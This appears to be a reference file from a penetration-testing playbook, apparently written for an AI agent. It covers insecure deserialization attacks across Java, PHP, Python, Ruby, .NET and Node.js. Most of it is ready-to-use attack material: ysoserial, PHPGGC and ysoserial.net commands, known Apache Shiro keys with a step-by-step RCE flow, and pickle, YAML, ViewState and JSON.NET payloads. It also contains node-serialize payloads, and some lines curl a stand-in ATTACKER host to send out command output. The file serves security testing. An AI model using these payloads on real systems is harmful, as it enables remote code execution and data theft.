# Insecure Deserialization — 完整 gadget 链 · 载荷构造 · 工具链细节

> 本文件是 `deserialization-insecure` playbook 的**参考细节层**（P3 拆分产物）。薄核心 `SKILL.md` 只保留可执行核心（思路·执行契约·指纹·检测方法论·各语言测试清单）；**具体 gadget 链内部、完整载荷命令、工具链细节**在此处，按需 `Read`。

> §Java / §PHP / §Python / §Quick Reference 与 §Ruby / §.NET / §Node 均为原版 playbook 细节（原 §2–§13），随 P3 拆分下沉至此；薄核心仅保留对应清单指针。

---

## 2. JAVA — GADGET CHAINS AND TOOLS

### ysoserial — 载荷构造（本地人工作业项）

> `ysoserial` 是**本地字节流构造器**，无 secbrowser 等价（不是"向目标发请求"）。测试者的测试动作是"构造好的字节流如何以登录态发出去"，那部分走 `repeater.send`（`body` 传 base64/hex 串、`useBrowserSession:true`）或 `browser.uploadFile`。以下命令仅供生成载荷用。

```bash
# Generate payload (example: CommonsCollections1 chain with command)
java -jar ysoserial.jar CommonsCollections1 "curl http://ATTACKER/pwned" > payload.bin

# Base64-encode for HTTP transport
java -jar ysoserial.jar CommonsCollections1 "id" | base64 -w0

# Common chains to try (ordered by frequency of vulnerable dependency):
# CommonsCollections1-7  — Apache Commons Collections 3.x / 4.x
# Spring1, Spring2       — Spring Framework
# Groovy1               — Groovy
# Hibernate1            — Hibernate
# JBossInterceptors1     — JBoss
# Jdk7u21               — JDK 7u21 (no extra dependency)
# URLDNS                — DNS-only confirmation (no RCE, works everywhere)
```

### URLDNS — Safe Confirmation Probe

URLDNS triggers a DNS lookup without RCE — safe for confirming deserialization without damage:

```bash
java -jar ysoserial.jar URLDNS "http://UNIQUE_TOKEN.burpcollaborator.net" > probe.bin
```

DNS hit on collaborator = confirmed deserialization. Then escalate to RCE chains.

### Commons Collections — The Classic Chain

The vulnerability exists when `org.apache.commons.collections` (3.x) is on the classpath and the application calls `readObject()` on untrusted data.

Key classes in the chain: `InvokerTransformer` → `ChainedTransformer` → `TransformedMap` → triggers `Runtime.exec()` during deserialization.

### Apache Shiro — rememberMe Deserialization

Shiro uses AES-CBC to encrypt serialized Java objects in the `rememberMe` cookie.

```text
Known hard-coded keys (SHIRO-550 / CVE-2016-4437):
kPH+bIxk5D2deZiIxcaaaA==          # most common default
wGJlpLanyXlVB1LUUWolBg==          # another common default in older versions
4AvVhmFLUs0KTA3Kprsdag==
Z3VucwAAAAAAAAAAAAAAAA==
```

**Attack flow**:
1. Detect: response sets `rememberMe=deleteMe` cookie on invalid session
2. Generate ysoserial payload (CommonsCollections6 recommended for broad compat)
3. AES-CBC encrypt with known key + random IV
4. Base64-encode → set as `rememberMe` cookie value
5. Send request → server decrypts → deserializes → RCE

**DNSLog confirmation** (before full RCE): use URLDNS chain → `java -jar ysoserial.jar URLDNS "http://xxx.dnslog.cn"` → encrypt → set cookie → check DNSLog for hit.

**Post-fix (random key)**: Key may still leak via padding oracle, or another CVE (SHIRO-721).

### WebLogic Deserialization

Multiple vectors:
- **T3 protocol** (port 7001): direct serialized object injection
- **XMLDecoder** (CVE-2017-10271): XML-based deserialization via `/wls-wsat/CoordinatorPortType`
- **IIOP protocol**: alternative to T3

```bash
# T3 probe — check if T3 is exposed:
nmap -sV -p 7001 TARGET
# Look for: "T3" or "WebLogic" in service banner
```
> secbrowser 无等价 RPC（非 HTTP 端口探测，超出网页流范围）→ **标记为本地人工作业项**，在资产侦察阶段一次性确认，不在测试步骤中手敲。Web 侧同类暴露（`/wls-wsat/CoordinatorPortType`、`/iiop`）改用 `browser.navigateAndCapture` + `browser.packetDetail` 判响应特征。

### Java RMI Registry

RMI Registry (port 1099) accepts serialized objects by design:

```bash
# ysoserial exploit module for RMI:
java -cp ysoserial.jar ysoserial.exploit.RMIRegistryExploit TARGET 1099 CommonsCollections1 "id"

# Requires: vulnerable library on target's classpath
# Works on: JDK <= 8u111 without JEP 290 deserialization filter
```

### JDK Version Constraints

| JDK Version | Impact |
|---|---|
| < 8u121 | RMI/LDAP remote class loading works |
| 8u121-8u190 | `trustURLCodebase=false` for RMI; LDAP still works |
| >= 8u191 | Both RMI and LDAP remote class loading blocked |
| >= 8u191 bypass | Use LDAP → return serialized gadget object (not remote class) |

---

## 3. PHP — unserialize AND PHAR

### Magic Method Chain

PHP deserialization triggers magic methods in order:

```
__wakeup()  → called immediately on unserialize()
__destruct() → called when object is garbage-collected
__toString() → called when object is used as string
__call()     → called for inaccessible methods
```

**Attack**: craft a serialized object whose `__destruct()` or `__wakeup()` triggers dangerous operations (file write, SQL query, command execution, SSRF).

### Serialized Object Format

```php
O:8:"ClassName":2:{s:4:"prop";s:5:"value";s:4:"cmd";s:2:"id";}
// O:LENGTH:"CLASS":PROP_COUNT:{PROPERTIES}
```

### phpMyAdmin Configuration Injection (Real-World Case)

phpMyAdmin `PMA_Config` class reads arbitrary files via `source` property:

```text
action=test&configuration=O:10:"PMA_Config":1:{s:6:"source";s:11:"/etc/passwd";}
```

### PHPGGC — PHP Gadget Chain Generator

```bash
# List available chains:
phpggc -l

# Generate payload (example: Laravel RCE):
phpggc Laravel/RCE1 system id

# Common chains:
# Laravel/RCE1-10
# Symfony/RCE1-4
# Guzzle/RCE1
# Monolog/RCE1-2
# WordPress/RCE1
# Slim/RCE1
```

### Phar Deserialization

Phar archives contain serialized metadata. Any file operation on a `phar://` URI triggers deserialization — even when `unserialize()` is never directly called.

**Triggering functions** (partial list):
```
file_exists()    file_get_contents()    fopen()
is_file()        is_dir()               copy()
filesize()       filetype()             stat()
include()        require()              getimagesize()
```

**Attack flow**:
1. Upload a valid file (e.g., JPEG with phar polyglot)
2. Trigger file operation: `file_exists("phar://uploads/avatar.jpg")`
3. PHP deserializes phar metadata → gadget chain executes

```bash
# Generate phar with PHPGGC:
phpggc -p phar -o exploit.phar Monolog/RCE1 system id
```

---

## 4. PYTHON — PICKLE

### __reduce__ Method

Python's `pickle.loads()` calls `__reduce__()` on objects during deserialization, which can return a callable + args:

```python
import pickle
import os

class Exploit:
    def __reduce__(self):
        return (os.system, ("id",))

payload = pickle.dumps(Exploit())
# Send payload to target that calls pickle.loads()
```

### Analyzing Pickle Opcodes

```python
import pickletools
pickletools.dis(payload)
# Shows opcodes: GLOBAL, REDUCE, etc.
# Look for GLOBAL referencing dangerous modules (os, subprocess, builtins)
```

### Common Python Deserialization Sinks

```python
pickle.loads(user_data)
pickle.load(file_handle)
yaml.load(data)           # PyYAML without Loader=SafeLoader
jsonpickle.decode(data)
shelve.open(path)
```

### Defensive Bypass: RestrictedUnpickler

Even when `RestrictedUnpickler.find_class` is used, check if the whitelist is too broad:

```python
class RestrictedUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if module == "builtins" and name in safe_builtins:
            return getattr(builtins, name)
        raise pickle.UnpicklingError(f"forbidden: {module}.{name}")
```

If `safe_builtins` includes `eval`, `exec`, or `__import__` → still exploitable.

---

## 7. QUICK REFERENCE — KEY PAYLOADS

```text
# Java — URLDNS confirmation
java -jar ysoserial.jar URLDNS "http://TOKEN.collab.net"

# Java — RCE via CommonsCollections
java -jar ysoserial.jar CommonsCollections1 "curl http://ATTACKER/pwned"

# PHP — Laravel RCE
phpggc Laravel/RCE1 system "id"

# PHP — Phar polyglot
phpggc -p phar -o exploit.phar Monolog/RCE1 system "id"

# Python — Pickle RCE
python3 -c "import pickle,os;print(pickle.dumps(type('X',(),{'__reduce__':lambda s:(os.system,('id',))})()).hex())"

# Shiro default key test
rememberMe=<AES-CBC(key=kPH+bIxk5D2deZiIxcaaaA==, payload=ysoserial_output)>
```

---

## Ruby Deserialization

### Ruby Marshal

- `Marshal.load` on untrusted data → RCE (Ruby's equivalent of Java's `ObjectInputStream`).
- Fingerprint: binary data starting with `\x04\x08` (hex `0408`); no common text header.
- Any class with `marshal_dump`/`marshal_load` can be a gadget.
- Docker / local verification: hex payload via `[hex_string].pack("H*")`:

```ruby
payload = ["040802"].pack("H*")  # Minimal Marshal header
Marshal.load(payload)            # triggers arbitrary code execution if gadget in scope
```

### Ruby YAML (YAML.load) — CVE-rich surface

- `YAML.load` (NOT `YAML.safe_load`) deserializes arbitrary Ruby objects — equivalent to `eval` for Ruby objects.
- Safe alternative: `YAML.safe_load` (Ruby 2.1+); `Psych.safe_load` also safe.

**Pre Ruby 2.7.2 — Gem::Requirement chain**:
```yaml
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::DependencyList
  type: :runtime
  specs:
    - !ruby/object:Gem::StubSpecification
      loaded_from: "|id"
```

**Ruby 2.x–3.x — Gem::Installer chain** (longer, multi-step: Gem::Installer → Gem::StubSpecification → Kernel#system):
```yaml
--- !ruby/hash:Gem::Installer
i: x
!ruby/hash:Gem::SpecFetcher
i: y
!ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::Package::TarReader
  io: &1 !ruby/object:Net::BufferedIO
    io: &1 !ruby/object:Gem::Package::TarReader::Entry
      read: 0
      header: "abc"
    debug_output: &1 !ruby/object:Net::WriteAdapter
      socket: &1 !ruby/object:Gem::RequestSet
        sets: !ruby/object:Net::WriteAdapter
          socket: !ruby/module 'Kernel'
          method_id: :system
        git_set: id    # <-- command to execute
      method_id: :resolve
```

- Always test: `YAML.load("--- !ruby/object:Gem::Installer\ni: x")` for class instantiation check.
- Universal detection: supply YAML that triggers DNS callback to confirm reachability:
```yaml
--- !ruby/object:Gem::Fetcher
uri: http://BURP_COLLAB/
```

### Tools
- `elttam/ruby-deserialization` — Ruby gadget chain generator
- `mbechler/ysoserial` (Ruby variant) / `frohoff/ysoserial` inspiration → check Ruby-specific forks
- `blind-ruby-deserialization` — blind/OOB verification framework

> secbrowser 适配：Ruby 侧多经非 HTTP 协议 / 本地，归为本地人工作业项；Web 侧若经 YAML 配置注入（如 Rails `config` 反序列化），改用 `browser.navigateAndCapture` + `browser.packetDetail` 判响应特征。

---

## .NET Deserialization

### Traffic Fingerprinting

| Indicator | Serializer |
|---|---|
| Hex `00 01 00 00 00` / Base64 `AAEAAD` (or `AAEAAAD/////`) | BinaryFormatter |
| Hex `FF 01` / Base64 `/w` | ViewState (ObjectStateFormatter) / DataContractSerializer |
| `__VIEWSTATE` hidden field | LosFormatter / ObjectStateFormatter |
| JSON with `$type` property | JSON.NET (Newtonsoft) TypeNameHandling |
| XML with `<ObjectDataProvider>` | XmlSerializer / NetDataContractSerializer |

### BinaryFormatter / LosFormatter

- Most dangerous — arbitrary type instantiation; deprecated in .NET 5+.
- `LosFormatter` wraps `BinaryFormatter` — same gadgets work.
- Tool: `ysoserial.net` — generate payloads for all .NET formatters:

```text
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "calc" -o base64
ysoserial.exe -f BinaryFormatter -g TextFormattingRunProperties -c "cmd /c whoami > C:\\out.txt" -o base64
ysoserial.exe -f Json.Net -g ObjectDataProvider -c "calc"
ysoserial.exe -f LosFormatter -g TypeConfuseDelegate -c "calc.exe" -o base64
```

### XmlSerializer + ObjectDataProvider

`ObjectDataProvider` + `XamlReader` chain for command execution:

```xml
<root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:od="http://schemas.microsoft.com/powershell/2004/04" type="System.Windows.Data.ObjectDataProvider">
  <od:MethodName>Start</od:MethodName>
  <od:MethodParameters><sys:String>cmd</sys:String><sys:String>/c calc</sys:String></od:MethodParameters>
  <od:ObjectInstance xsi:type="System.Diagnostics.Process"/>
</root>
```

### ViewState (ASP.NET)

- If `__VIEWSTATE` is not MAC-protected (`enableViewStateMac=false`, or .NET < 4.5 legacy):
```text
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami" --validationalg="SHA1" --validationkey="KNOWN_KEY"
```
- Leak `machineKey` from `web.config` (via LFI / backup) → forge ViewState with valid MAC.
- Tool: `NotSoSecure/Blacklist3r` — decrypt / forge ViewState with known `machineKey`.

### JSON.NET with TypeNameHandling

```json
{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","MethodParameters":{"$type":"System.Collections.ArrayList","$values":["cmd","/c whoami"]},"ObjectInstance":{"$type":"System.Diagnostics.Process, System"}}
```
Vulnerable when `TypeNameHandling` is set to `Auto`, `Objects`, `Arrays`, or `All`.

### POP gadgets & Tools
- POP gadgets: `ObjectDataProvider`, `ExpandedWrapper`, `AssemblyInstaller.set_Path`, `WindowsIdentity`.
- `pwntester/ysoserial.net` — primary .NET deserialization payload generator.
- `NotSoSecure/Blacklist3r` — decrypt / forge ViewState with known `machineKey`.
- Gadget chains: TypeConfuseDelegate, TextFormattingRunProperties, PSObject, ActivitySurrogateSelectorFromFile.

> secbrowser 适配：ViewState / JSON.NET 若经 HTTP 接口（hidden field / JSON body），走 `repeater.send` / `intruder.run`；BinaryFormatter/LosFormatter / 本地工具链归为本地人工作业项（非 HTTP 端口 / 协议，超出网页流范围）。

---

## Node.js Deserialization

### node-serialize (IIFE Pattern)

- `node-serialize` uses `eval()` internally; payload uses `_$$ND_FUNC$$_` marker + IIFE; trailing `()` makes it an Immediately Invoked Function Expression that executes on `unserialize()`.

```javascript
// Full HTTP exploit (in cookie or body):
{"username":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://ATTACKER/?x=$(id|base64)',function(e,o,s){});}()","email":"test@test.com"}

// Or:
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id',function(error,stdout,stderr){console.log(stdout)})}()"}
```

### funcster

- `funcster` deserializes functions via `constructor.constructor` pattern:

```javascript
{"__js_function":"function(){var net=this.constructor.constructor('return require')()('child_process');return net.execSync('id').toString();}"}
```

### cryo

- Similar to funcster — serializes JS objects with function support.

### PHP create_function + Deserialization Combo

- When a PHP class uses `create_function` in `__destruct` or `__wakeup`: serialize an object where the lambda body becomes `function(){ ;}system('id');/* }` (closing original body + injecting command).
- In serialized form, private properties need `\0ClassName\0` prefix:

```php
O:7:"Noteasy":2:{s:19:"\0Noteasy\0method_name";s:15:"create_function";s:14:"\0Noteasy\0args";s:21:";}system('id');/*";}
// Generic form:
O:8:"ClassName":2:{s:13:"\0ClassName\0func";s:15:"create_function";s:12:"\0ClassName\0arg";s:18:";}system('id');/*";}
```

> secbrowser 适配：Node/PHP 侧若经 HTTP 接口（如 JSON body 反序列化），走 `repeater.send` / `intruder.run`；本地脚本类归为本地人工作业项。
